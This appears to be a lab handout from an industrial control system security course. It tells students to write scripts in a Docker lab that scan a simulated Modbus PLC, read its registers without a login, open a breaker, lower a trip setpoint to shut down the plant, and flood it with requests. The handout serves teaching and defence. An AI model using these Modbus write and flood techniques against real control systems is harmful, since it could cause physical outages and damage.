# Your attack scripts (Week 2): you write these

Run them from inside the attacker container:
`docker compose exec attacker bash`, then `python scripts/<name>.py`

| Script | What it does | Hint |
|---|---|---|
| `recon.sh` | Find the PLC and what it is | `nmap -sV -p 502 172.30.0.0/24`, then `nmap -p 502 --script modbus-discover 172.30.0.10` |
| `read_all.py` | Read every register and coil, with no login | `ModbusTcpClient`, `read_holding_registers`, `read_coils` (see `hmi/hmi.py`) |
| `open_breaker.py` | Open breaker 2 (coil 1) | `write_coil(1, False, slave=1)`, function code 5 |
| `lower_setpoint.py` | Set the trip setpoint (register 10) to 20, which trips the whole plant | `write_register(10, 20, slave=1)`, function code 6 |
| `flood.py` | Send thousands of requests fast | a loop, or several threads |
| `restore.py` | Put everything back (setpoint 85, breakers on) | function codes 15 and 6 |

While each attack runs, record it:
`tcpdump -i eth0 -w /captures/<attack>.pcap port 502`, then open the file in Wireshark on Windows.
For each attack, write in `docs/attacks.md`: the command, what the HMI showed, the PLC log, and the impact.
